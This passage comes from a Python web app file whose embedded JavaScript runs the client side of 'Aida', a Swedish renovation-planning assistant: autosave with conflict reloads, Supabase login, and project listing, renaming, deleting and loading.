// and lands in the row it was sent to.
const SAVE_WAIT_MS = 15000;
async function flushPendingSave() {
  if (_conflictReload) return _waitForConflictReload();
  let pending = !!saveTimeout || _saveRetryArmed;
  if (!pending && !_savePromise) return true;
  if (saveTimeout) { clearTimeout(saveTimeout); saveTimeout = null; }
  if (_savePromise) {
    let ran = false;
    try { ran = await _withTimeout(_savePromise, SAVE_WAIT_MS); } catch (e) {}
    if (ran === 'conflict') return _waitForConflictReload();
    if (ran === 'timeout') {
      // An edit was waiting behind the stalled save. Put it back in the
      // debounce, so staying still saves it once the stalled one lets go;
      // leaving clears it (leaveCurrentAnalysis).
      if (pending) scheduleAutoSave();
      return false;
    }
    // An edit made while it ran re-armed the timer; a failure armed the retry.
    if (saveTimeout) { clearTimeout(saveTimeout); saveTimeout = null; pending = true; }
    if (ran !== true) pending = true;
  }
  if (!pending) return true;
  const result = await _withTimeout(autoSave(), SAVE_WAIT_MS);
  if (result === 'conflict') return _waitForConflictReload();
  return result === true;
}

// Bounded like the saves: a reload that stalls must not hold every later
// switch, logout and "Nytt projekt". After SAVE_WAIT_MS the user is asked.
async function _waitForConflictReload() {
  const reload = _conflictReload;
  if (!reload) return 'conflict';
  return (await _withTimeout(reload, SAVE_WAIT_MS)) === 'timeout' ? false : 'conflict';
}

// The promise's value, or 'timeout' after ms. The promise itself runs on.
function _withTimeout(promise, ms) {
  let timer;
  const timeout = new Promise(res => { timer = setTimeout(() => res('timeout'), ms); });
  return Promise.race([promise, timeout]).finally(() => clearTimeout(timer));
}

// Before replacing the analysis on screen: save what is pending, and if that
// fails, let the user stay rather than lose the edit without a word.
async function leaveCurrentAnalysis() {
  const saved = await flushPendingSave();
  if (saved === true) return true;
  // Another window's newer version has just been loaded, with a notice saying
  // so. Stay, so it is read on the analysis it is about.
  if (saved === 'conflict') return false;
  const leave = confirm('Den senaste ändringen i det här projektet kunde inte sparas. Byter du nu försvinner den. Byta ändå?');
  // Leaving drops the edit, as the question says. Its timer must not fire
  // later against whatever is on screen then (an emptied new project would
  // POST as a row of its own).
  if (leave) {
    if (saveTimeout) { clearTimeout(saveTimeout); saveTimeout = null; }
    _saveRetryArmed = false;
  }
  return leave;
}

// Leaving the analysis while a step runs drops that step's answer (lateReply).
// Ask first, so it is a choice and not a surprise.
function confirmLeaveDuringRun() {
  if (!_runInFlight) return true;
  return confirm('Aida arbetar fortfarande med det här projektet. Byter du nu sparas inte svaret, och du får köra steget igen. Byta ändå?');
}

// Another window saved this analysis after this one last read it. Its version
// wins: writing this window's copy over it would silently undo that work.
// Reload and say so; what was edited here since the last save is what is lost.
async function handleSaveConflict() {
  if (saveTimeout) { clearTimeout(saveTimeout); saveTimeout = null; }
  // Only when the reload drew: a switch or "Nytt projekt" can supersede it.
  if (!(await loadAnalysis(currentAnalysisId, {force: true}))) return;
  showNotice('Analysen hade ändrats i ett annat fönster, så den senaste versionen har laddats här. '
    + 'Det du ändrade i det här fönstret efter förra sparningen kom inte med. Gör om det om det behövs.');
}

async function autoSave() {
  // Nothing can be saved without a login, so there is nothing to report either.
  if (!supabaseClient || !currentUser) return true;
  // A save already running means this call would drop whatever changed since it
  // started. Come back instead of returning: the debounce timer has already
  // fired, so nothing else is going to retry, and the edit disappears with no
  // error anywhere. Typing in the metadata dialog and closing it is where that
  // shows most, because there is no later step that resaves the field.
  if (saveInProgress) {
    if (saveTimeout) clearTimeout(saveTimeout);
    saveTimeout = setTimeout(() => { saveTimeout = null; return autoSave(); }, 500);
    return;
  }
  saveInProgress = true;
  let saveDone;
  _savePromise = new Promise(res => { saveDone = res; });
  // Read before the first await, like the payload below: a switch while this
  // save is in flight must not hand its result to the analysis then on screen.
  const epoch = analysisEpoch;
  const indicator = document.getElementById('saveIndicator');
  // A timer left from the last save must not hide this one.
  if (indicator) { clearTimeout(indicator._hide); indicator.textContent = 'Sparar...'; indicator.style.visibility = 'visible'; indicator.style.color = 'var(--kk-gray-500)'; }
  // authFetch turns every non-JSON body into {error}, so a failed save does not
  // throw: it has to be read off the response, or the indicator says "Sparat"
  // over a 404, 401 or 500.
  const failed = (r, result) => !r.ok || !result || result.error;
  const reason = (r, result) => (result && result.error) || ('HTTP ' + r.status);
  let ok = false;
  // The payload is built inside the try: a throw here used to skip the finally,
  // leave saveInProgress set, and every later save waited on it for good.
  try {
    // Directives persist per analysis. Until a dedicated column exists, they ride
    // inside project_data (the server's Project.from_dict ignores unknown keys).
    // Spread so we never mutate the working state.project object.
    const projectDataToSave = state.project
      ? Object.assign({}, state.project, {directives: state.directives,
                                          selection_intent: state.selectionIntent,
                                          mode: state.mode,
                                          overrides: state.overrides})
      : null;
    const analysisData = {
      // Falls back to the property before 'Nytt projekt': someone who names the
      // building before describing the job has already said something more useful
      // than the placeholder.
      name: state.project ? (state.project.name || state.project.building_type || 'Nytt projekt')
                          : (state.propertyRef || 'Nytt projekt'),
      status: state.step,
      project_data: projectDataToSave,
      baseline_data: state.baseline,
      alternatives_data: state.alternatives,
      selections_data: Object.keys(state.selections || {}).length > 0 ? state.selections : null,
      report_markdown: state.reportMarkdown,
      // Increment 4: the conversation gets its own column, not a project_data
      // piggyback like directives — project_data is null until intake succeeds,
      // and the advisory questions we most want to keep happen before that.
      conversation_data: (state.conversation && state.conversation.length) ? state.conversation : null,
      // Own column, like conversation_data and for the same reason: an analysis
      // opened straight in follow-up mode has no project_data to ride in until
      // intake has run, and following up a job Aida never calculated is a normal
      // case, not an edge one.
      as_built_data: Object.keys(state.as_built || {}).length ? state.as_built : null,
      // Own column (§14.3), and null when the last file is removed so the row
      // stops pointing at files that are gone.
      attachments_data: (state.attachments && state.attachments.length) ? state.attachments : null,
      // Own column (§13.2), null for an empty sheet so the row carries nothing it
      // does not need.
      sheet_data: (state.sheet && state.sheet.blocks && state.sheet.blocks.length) ? state.sheet : null,
      property_ref: state.propertyRef || null,
      // The month input gives 'YYYY-MM'; the column is a DATE, so anchor it to the
      // first of the month. We only ever show the month back, so the day is a
      // storage detail and never a claim about precision we do not have.
      planned_start: state.plannedStart ? (state.plannedStart + '-01') : null,
    };
    if (currentAnalysisId) {
      const body = _analysisUpdatedAt
        ? Object.assign({expected_updated_at: _analysisUpdatedAt}, analysisData) : analysisData;
      const r = await authFetch('/api/analyses/' + currentAnalysisId, {
        method: 'PUT', headers: {'Content-Type':'application/json'},
        body: JSON.stringify(body),
      });
      const result = await r.json();
      if (r.status === 409 && result && result.conflict) {
        if (indicator) { indicator.textContent = 'Sparfel'; indicator.title = reason(r, result); indicator.style.color = 'var(--kk-dark-red)'; }
        // The reload is kept, so a switch waiting on this save can wait for it too.
        if (epoch === analysisEpoch) {
          // Cleared only by its own reload: a second conflict's handle must
          // survive the first one settling.
          const reload = handleSaveConflict().finally(() => { if (_conflictReload === reload) _conflictReload = null; });
          _conflictReload = reload;
        }
        ok = 'conflict';
        return ok;
      }
      if (failed(r, result)) throw new Error(reason(r, result));
      if (epoch === analysisEpoch && result.updated_at) _analysisUpdatedAt = result.updated_at;
    } else {
      const r = await authFetch('/api/analyses', {
        method: 'POST', headers: {'Content-Type':'application/json'},
        body: JSON.stringify(analysisData),
      });
      const result = await r.json();
      if (failed(r, result) || !result.id) throw new Error(reason(r, result));
      // The row belongs to the analysis this save was made from. If the user
      // has moved on, it stays in the list under that name and the view on
      // screen keeps its own id.
      if (epoch === analysisEpoch) {
        currentAnalysisId = result.id;
        _analysisUpdatedAt = result.updated_at || null;
        // The chat written before the row existed sits in the 'new' bucket.
        // Move it to this analysis's key so a reload before the next autosave
        // still finds it locally. Written directly: _saveConversation would
        // schedule a second save of what this POST just stored.
        try {
          localStorage.removeItem('aida_chat_new');
          localStorage.setItem(_chatStorageKey(), JSON.stringify(state.conversation));
        } catch(e) {}
      }
      await loadAnalysesList();
    }
    _saveRetryArmed = false;
    ok = true;
    if (indicator) { indicator.textContent = 'Sparat'; indicator.title = ''; indicator.style.color = 'var(--kk-gray-500)'; indicator._hide = setTimeout(() => { indicator.style.visibility = 'hidden'; }, 2000); }
  } catch (e) {
    console.error('Auto-save failed:', e);
    if (indicator) { indicator.textContent = 'Sparfel'; indicator.title = 'Ändringarna är inte sparade: ' + e.message; indicator.style.color = 'var(--kk-dark-red)'; }
    // Most failures are passing (a cold start, a timeout). One retry on its
    // own; if that fails too the red indicator stays until the next edit.
    if (!_saveRetryArmed && epoch === analysisEpoch && !saveTimeout) {
      _saveRetryArmed = true;
      saveTimeout = setTimeout(() => { saveTimeout = null; return autoSave(); }, 5000);
    }
  }
  finally { saveInProgress = false; _savePromise = null; saveDone(ok); }
  return ok;
}

if (HAS_SUPABASE && SUPABASE_URL && SUPABASE_ANON_KEY) {
  supabaseClient = supabase.createClient(SUPABASE_URL, SUPABASE_ANON_KEY);
  initAuth();
} else {
  // Utan auth finns ingen inloggning att vänta in, så introduktionen visas direkt.
  openWelcome();
}

// Reflect persisted sound preference in the toggle label on load.
updateSoundToggle();

// The mode buttons ship with Stegvis marked active in the markup; this keeps
// that honest if the default ever changes, and hides the step rail when an
// analysis loads straight into the sheet.
applyModeChrome();

async function initAuth() {
  const { data: { session } } = await supabaseClient.auth.getSession();
  if (session) { onLogin(session); }
  else { showAuth(); }
  supabaseClient.auth.onAuthStateChange((event, session) => {
    if (event === 'SIGNED_IN' && session) {
      if (!currentUser) onLogin(session);
    }
    else if (event === 'SIGNED_OUT') { currentUser = null; showAuth(); }
  });
}

function showAuth() {
  document.getElementById('authOverlay').style.display = 'flex';
  document.getElementById('appContainer').style.display = 'none';
}

function showApp() {
  document.getElementById('authOverlay').style.display = 'none';
  document.getElementById('appContainer').style.display = '';
  // Först efter inloggning, annars staplas introduktionen på inloggningsrutan.
  openWelcome();
}

async function onLogin(session) {
  currentUser = session.user;
  document.getElementById('userEmail').textContent = currentUser.email;
  showApp();
  const list = await loadAnalysesList();
  if (list && list.length > 0) { await loadAnalysis(list[0].id); }
}

async function handleAuth() {
  const email = document.getElementById('authEmail').value.trim();
  const password = document.getElementById('authPassword').value;
  const errorEl = document.getElementById('authError');
  errorEl.style.display = 'none';
  if (!email || !password) {
    errorEl.textContent = 'Fyll i e-post och lösenord';
    errorEl.style.display = 'block';
    return;
  }
  document.getElementById('authSubmitBtn').disabled = true;
  try {
    const result = isSignup
      ? await supabaseClient.auth.signUp({ email, password })
      : await supabaseClient.auth.signInWithPassword({ email, password });
    if (result.error) {
      const AUTH_ERRORS = {'Invalid login credentials':'Fel e-post eller l\u00f6senord.','Email not confirmed':'Bekr\u00e4fta din e-post innan du loggar in.','User already registered':'Det finns redan ett konto med den e-postadressen.','Password should be at least 6 characters':'L\u00f6senordet m\u00e5ste vara minst 6 tecken.'};
      errorEl.textContent = AUTH_ERRORS[result.error.message] || result.error.message;
      errorEl.style.display = 'block';
    } else if (isSignup && !result.data.session) {
      errorEl.textContent = 'Kolla din e-post för bekräftelselänk';
      errorEl.style.display = 'block';
      errorEl.style.color = 'var(--kk-saving)';
    }
  } catch (e) {
    errorEl.textContent = e.message;
    errorEl.style.display = 'block';
  }
  document.getElementById('authSubmitBtn').disabled = false;
}

function toggleAuthMode(e) {
  e.preventDefault();
  isSignup = !isSignup;
  document.getElementById('authSubmitBtn').textContent = isSignup ? 'Skapa konto' : 'Logga in';
  document.getElementById('authToggleText').textContent = isSignup ? 'Har redan konto?' : 'Inget konto?';
  document.getElementById('authToggleLink').textContent = isSignup ? 'Logga in' : 'Skapa konto';
  document.getElementById('authError').style.display = 'none';
}

async function handleLogout() {
  // After signOut autoSave has no user and returns, so a waiting edit would
  // simply vanish.
  if (!(await leaveCurrentAnalysis())) return;
  await supabaseClient.auth.signOut();
  currentUser = null;
  // The same reset as "Nytt projekt": without it the previous user's analysis
  // stayed on screen, and the next user's first edit saved it as a row of theirs.
  await createNewProject({force: true, discardPending: true});
  showAuth();
}

// === Project dropdown ===
function toggleProjectMenu() {
  const m = document.getElementById('projectMenu');
  const u = document.getElementById('userMenu');
  if (u) u.style.display = 'none';
  m.style.display = m.style.display === 'none' ? 'block' : 'none';
}

// === Project rename ===
function startRenameProject() {
  document.getElementById('projectMenu').style.display = 'none';
  const span = document.getElementById('projectName');
  if (!span) return;
  const current = (state.project && state.project.name) ? state.project.name : span.textContent;
  const input = document.createElement('input');
  input.type = 'text';
  input.className = 'project-rename-input';
  input.value = current === 'Nytt projekt' ? '' : current;
  input.placeholder = 'Projektnamn';
  input.maxLength = 80;
  span.style.display = 'none';
  span.parentNode.insertBefore(input, span);
  input.focus();
  input.select();
  const commit = (save) => {
    if (!input.parentNode) return;
    const next = input.value.trim();
    if (save && next) {
      if (!state.project) state.project = {name: next};
      else state.project.name = next;
      span.textContent = next;
      if (HAS_SUPABASE && currentUser) scheduleAutoSave();
    }
    input.remove();
    span.style.display = '';
  };
  input.addEventListener('keydown', (e) => {
    if (e.key === 'Enter') { e.preventDefault(); commit(true); }
    else if (e.key === 'Escape') { e.preventDefault(); commit(false); }
  });
  input.addEventListener('blur', () => commit(true));
}

function toggleUserMenu() {
  const m = document.getElementById('userMenu');
  const p = document.getElementById('projectMenu');
  if (p) p.style.display = 'none';
  m.style.display = m.style.display === 'none' ? 'block' : 'none';
}

document.addEventListener('click', (e) => {
  const pd = document.getElementById('projectDropdown');
  const ud = document.getElementById('userDropdown');
  if (pd && !e.target.closest('#projectDropdown')) document.getElementById('projectMenu').style.display = 'none';
  if (ud && !e.target.closest('#userDropdown')) document.getElementById('userMenu').style.display = 'none';
});

async function loadAnalysesList() {
  if (!supabaseClient || !currentUser) return null;
  try {
    const r = await authFetch('/api/analyses');
    const list = await r.json();
    const container = document.getElementById('projectList');
    if (!container) return list;
    container.innerHTML = '';
    if (list && list.length > 0) {
      list.forEach(a => {
        const item = document.createElement('div');
        item.className = 'dropdown-item' + (a.id === currentAnalysisId ? ' active' : '');
        item.style.cssText = 'display:flex;align-items:center;justify-content:space-between;cursor:pointer';
        // Name on top, building and month underneath when they are set. The second
        // line is what tells the user the metadata actually stuck; without it the
        // dialog writes into a void and nobody fills it in twice.
        const textWrap = document.createElement('div');
        textWrap.style.cssText = 'flex:1;min-width:0';
        const nameSpan = document.createElement('div');
        nameSpan.textContent = a.name || 'Nytt projekt';
        nameSpan.style.cssText = 'overflow:hidden;text-overflow:ellipsis;white-space:nowrap';
        textWrap.appendChild(nameSpan);
        const meta = [a.property_ref, a.planned_start ? String(a.planned_start).slice(0, 7) : '']
          .filter(Boolean).join(', ');
        if (meta) {
          const metaLine = document.createElement('div');
          metaLine.className = 'project-meta-line';
          metaLine.textContent = meta;
          textWrap.appendChild(metaLine);
        }
        textWrap.onclick = () => { loadAnalysis(a.id); toggleProjectMenu(); };
        item.appendChild(textWrap);
        const del = document.createElement('button');
        del.style.cssText = 'background:none;border:none;cursor:pointer;color:var(--kk-gray-500);padding:2px 4px;flex-shrink:0';
        del.title = 'Ta bort';
        del.innerHTML = '\u2715';
        del.onclick = async (e) => {
          e.stopPropagation();
          if (!confirm('Ta bort "' + (a.name || 'Nytt projekt') + '"?')) return;
          try {
            const r = await authFetch('/api/analyses/' + a.id, {method:'DELETE'});
            const d = await r.json();
            // A refused delete must leave the view alone: clearing it for a
            // row that still exists looks like the delete worked.
            if (!r.ok || (d && d.error)) { alert('Kunde inte ta bort: ' + ((d && d.error) || ('HTTP ' + r.status))); return; }
            // The row is gone, so a pending edit has nowhere to go.
            if (a.id === currentAnalysisId) await createNewProject({force: true, discardPending: true});
            await loadAnalysesList();
          } catch(ex) { alert('Kunde inte ta bort.'); }
        };
        item.appendChild(del);
        container.appendChild(item);
      });
    } else {
      container.innerHTML = '<div style="padding:8px 16px;font-size:12px;color:var(--kk-gray-500)">Inga projekt ännu</div>';
    }
    return list;
  } catch(e) { console.error('Failed to load list:', e); return null; }
}

// opts.force: skip the questions (a reload after a save conflict is not the
// user leaving anything).
async function loadAnalysis(id, opts) {
  opts = opts || {};
  if (!opts.force) {
    if (!confirmLeaveDuringRun()) return;
    if (!(await leaveCurrentAnalysis())) return;
  }
  const seq = ++_loadSeq;
  // A newer load supersedes a pending conflict reload; later switches must not
  // wait on one that can no longer draw.
  _conflictReload = null;
  try {
    const r = await authFetch('/api/analyses/' + id);
    const data = await r.json();
    // Another analysis, or a new project, was asked for while this one loaded.
    if (seq !== _loadSeq) return;
    if (!r.ok || !data || data.error) {
      showNotice('Kunde inte öppna projektet: ' + ((data && data.error) || ('HTTP ' + r.status)) + '. Försök igen om en stund.');
      return;
    }
    currentAnalysisId = id;
    analysisEpoch++;
    _openAltGroups.clear();
    _analysisUpdatedAt = data.updated_at || null;
    _saveRetryArmed = false;
    // A step still running belongs to the analysis left behind; its answer is
    // dropped when it lands (lateReply), so this one must not wait for it.
    setLoading(false);
    // Increment 4: the analysis carries its own conversation, so switching
    // project swaps the whole transcript AND the model's context together. The
    // previous project's turns cannot leak in, because they are not in this
    // array. restoreUI renders it (and falls back to localStorage for analyses
    // saved before this shipped).
    state.conversation = Array.isArray(data.conversation_data) ? data.conversation_data : [];
    state.pendingIntake = null;
    state.project = data.project_data;
    state.baseline = data.baseline_data;
    state.alternatives = data.alternatives_data;
    state.selections = data.selections_data || {};
    state.reportMarkdown = data.report_markdown;
    state.step = data.status || 'idle';
    state.propertyRef = data.property_ref || '';
    // DATE comes back as 'YYYY-MM-DD'; the month input wants 'YYYY-MM'.
    state.plannedStart = data.planned_start ? String(data.planned_start).slice(0, 7) : '';
    // Restore standing directives (piggybacked in project_data); keep the working
    // project object clean of the persistence-only key.
    state.directives = (state.project && state.project.directives)
      ? state.project.directives : {global: [], byComponent: {}};
    if (state.project && 'directives' in state.project) delete state.project.directives;
    _ensureDirectives();
    // Same piggyback for selection intent. An analysis saved before increment 3
    // has no key, loads as empty, and backfills from its selections — i.e.
    // today's behaviour, with the choices preserved.
    state.selectionIntent = (state.project && state.project.selection_intent)
      ? state.project.selection_intent : {};
    if (state.project && 'selection_intent' in state.project) delete state.project.selection_intent;
    backfillIntent();
    // Same piggyback for the mode. Anything unrecognised (an older analysis, a
    // key from a mode that no longer exists) falls back to Stegvis rather than
    // leaving the view in a shape nothing can render.
    const savedMode = state.project && state.project.mode;
    state.mode = MODES.indexOf(savedMode) === -1 ? 'stepwise' : savedMode;
    if (state.project && 'mode' in state.project) delete state.project.mode;
    // And the overrides. An analysis saved before §12.5 has none, which loads as
    // {} and renders exactly as it always did.
    state.overrides = (state.project && state.project.overrides) || {};
    if (state.project && 'overrides' in state.project) delete state.project.overrides;
    // What was actually installed has its own column, so it loads straight and
    // needs no delete. state.followup is derived and never stored: leaving a
    // previous project's outcome table up while this one's is fetched would show
    // one project's numbers under another project's name.
    state.as_built = data.as_built_data || {};
    state.followup = null;
    // Before restoreUI, which draws the transcript's file chips against this list.
    state.attachments = Array.isArray(data.attachments_data) ? data.attachments_data : [];
    _resetAttachmentSession();
    // An analysis saved before §13 has no sheet and opens with an empty one.
    state.sheet = (data.sheet_data && Array.isArray(data.sheet_data.blocks)) ? data.sheet_data : emptySheet();
    // An editor left open belongs to the analysis left behind, whose ids repeat here.
    sheetDraft = null;
    document.getElementById('projectName').textContent = data.name || 'Nytt projekt';
    restoreUI();
    // Drawing the analysis is not an edit. restoreUI's greeting for an analysis
    // without a stored conversation goes through addMsg, which schedules a
    // save; left alone, merely opening an analysis would write every column
    // back two seconds later.
    if (saveTimeout) { clearTimeout(saveTimeout); saveTimeout = null; }
    renderAttachmentTray();
    await loadAnalysesList();
    return true;
  } catch(e) {
    console.error('Failed to load analysis:', e);
    showNotice('Kunde inte öppna analysen. Kontrollera nätverket och försök igen.');
  }
}

function restoreUI() {
  ['projekt','baslinje','alternativ','rapport'].forEach(t => {
    const el = document.getElementById('tab-' + t); if (el) el.disabled = true;
  });
  resetProgressRail();

  applyModeChrome();

  if (state.project) { enableTab('projekt'); setProgressStep('planering'); }
  if (state.baseline) { enableTab('baslinje'); setProgressStep('baslinje'); }
  if (state.alternatives) { enableTab('alternativ'); setProgressStep('sammanstallning'); }
  if (state.reportMarkdown) { enableTab('rapport'); setProgressStep('uppfoljning'); switchTab('rapport'); }
  else if (state.alternatives) { switchTab('alternativ'); }
  else if (state.baseline) { switchTab('baslinje'); }
  else if (state.project) { switchTab('projekt'); }
  // An empty analysis has nothing to switch to, but the sheet still has four
  // sections to show and one of them says how to start. The tab view keeps its
  // own empty state, which is the same sentence in a different place.
  else if (isSheet()) { renderSheet(); }

  const msgs = document.getElementById('messages');
  msgs.innerHTML = '';

  let localChat = null;
  try { localChat = JSON.parse(localStorage.getItem(_chatStorageKey())); } catch(e) {}
  const savedChat = conversationToRestore(state.conversation, localChat);
  state.conversation = [];

  if (savedChat.length > 0) {
    savedChat.forEach(m => {
      const d = document.createElement('div');
      d.className = 'msg ' + m.cls;
      if (m.cls === 'bot' || m.cls === 'system') { d.innerHTML = renderMd(m.text); }
      else { d.textContent = m.text; }
      if (Array.isArray(m.attachments) && m.attachments.length) d.appendChild(msgAttachmentsEl(m.attachments));
      // Restore confirm buttons for current step only
      if (m.confirm && (
        (state.step === 'intake_done' && m.confirm.btnLabel.includes('baslinje')) ||
        (state.step === 'baseline_done' && m.confirm.btnLabel.includes('alternativ'))
      )) {
        d.innerHTML += '<div class="confirm-actions"><button class="btn-confirm" onclick="confirmStep()">' + m.confirm.btnLabel + '</button></div><div class="confirm-hint">' + m.confirm.hint + '</div>';
      } else if (m.confirm) {
        // Past confirm — show as completed
        d.innerHTML += '<div class="confirm-actions"><button class="btn-confirm" disabled style="background:var(--kk-gray-200);color:var(--kk-text);cursor:default;pointer-events:none">Bekr\u00e4ftad \u2713</button></div>';
      }
      msgs.appendChild(d);
    });
    state.conversation = savedChat;
    const last = msgs.lastElementChild;
    if (last) last.scrollIntoView({behavior:'smooth'});
  } else {
    // Fallback: reconstruct summary from state
    if (!state.project) {
      addMsg('Hej! Beskriv ditt projekt. Berätta vad byggnaden används till, byggnadsår, ungefärlig yta och vilka behoven är.', 'bot');
    } else {
      addMsg('Projekt laddat: ' + (state.project.building_type || 'Okänt') + ', ' + (state.project.area_bta || '?') + ' m\u00b2.', 'bot');
      if (state.step === 'intake_done') {
        const summary = intakeSummary(state.project);
        addConfirmMsg(summary.text, summary.btnLabel, summary.hint);
      } else if (state.step === 'baseline_done') {
        addConfirmMsg(baselineDoneMsg(), 'Bekr\u00e4fta och s\u00f6k alternativ \u2192',
                      'Skriv i chatten om du vill korrigera n\u00e5got.');
      } else if (state.step === 'alternatives_done') addMsg('V\u00e4lj alternativ per komponent i resultatpanelen.', 'bot');
      else if (state.step === 'report_done') addMsg('Rapporten \u00e4r klar.', 'bot');
    }
  }
  updatePlaceholder();
  // Restoring into follow-up mode: the outcome table is derived server-side, so
  // renderSheet above drew three sections with nothing in them. Ask now.
  if (isFollowup()) refreshFollowup();
}

// opts.force: skip the questions. opts.discardPending: drop a waiting edit
// instead of saving it (the row it belongs to was just deleted).
async function createNewProject(opts) {
  opts = opts || {};
  // Without an account nothing is saved, so a reset here is the only way to
  // lose the current description. With Supabase the old project stays in the
  // list and this is just a switch.
  if (!HAS_SUPABASE && state.project && !confirm('Börja om med ett nytt projekt? Det du beskrivit försvinner.')) return;
  if (!opts.force && !confirmLeaveDuringRun()) return;
  if (opts.discardPending) {
    if (saveTimeout) { clearTimeout(saveTimeout); saveTimeout = null; }
  } else if (!(await leaveCurrentAnalysis())) {
    return;
  }
  _saveRetryArmed = false;
  _analysisUpdatedAt = null;
  // Close, never toggle: this runs from the top-bar button too, where the menu
  // is already closed and a toggle would open it on top of the fresh project.
  const menu = document.getElementById('projectMenu');
  if (menu) menu.style.display = 'none';
  // Null the id BEFORE removing, so we clear the "new" chat bucket — not the
  // previous project's saved chat log (which must survive switching back).
  currentAnalysisId = null;
  analysisEpoch++;
  _openAltGroups.clear();
  _loadSeq++;
  _conflictReload = null;
  try { localStorage.removeItem(_chatStorageKey()); } catch(e) {}
  state.conversation = [];
  state.project = null; state.baseline = null; state.alternatives = null;
  state.selections = {}; state.pendingIntake = null; state.reportMarkdown = null;
  state.step = 'idle';
  state.directives = {global: [], byComponent: {}};
  state.selectionIntent = {};
  state.overrides = {};
  state.as_built = {};
  state.followup = null;
  state.propertyRef = '';
  state.plannedStart = '';
  state.sheet = emptySheet();
  sheetDraft = null;
  // The previous project keeps its files; this one starts with none.
  state.attachments = [];
  _resetAttachmentSession();
  renderAttachmentTray();
  document.getElementById('projectName').textContent = 'Nytt projekt';
  ['projekt','baslinje','alternativ','rapport'].forEach(t => {
    const el = document.getElementById('tab-' + t); if (el) el.disabled = true;
  });
  // Also reset the flag, not just the buttons. It stayed true across a new
  // project before, so a mode round-trip could bring the strip back with four
  // dead tabs in it.
  _anyTabEnabled = false;
  applyTabStripChrome();
  document.getElementById('resultContent').innerHTML = '<div class="empty-state"><p>Beskriv ditt projekt i chatten för att börja.</p></div>';
  resetProgressRail();
  const msgs = document.getElementById('messages');
  msgs.innerHTML = '';
  addMsg('Hej! Beskriv ditt projekt. Berätta vad byggnaden används till, byggnadsår, ungefärlig yta och vilka behoven är.', 'bot');
  setLoading(false);
}
</script>
</body>
</html>
"""


def main():
    import argparse
    parser = argparse.ArgumentParser(description='Aida Web UI')
    parser.add_argument('--port', type=int, default=5002)
    parser.add_argument('--host', type=str, default='127.0.0.1')
    args = parser.parse_args()

    print(f"Aida web UI: http://{args.host}:{args.port}")
    app.run(host=args.host, port=args.port, debug=False)


if __name__ == '__main__':
    main()
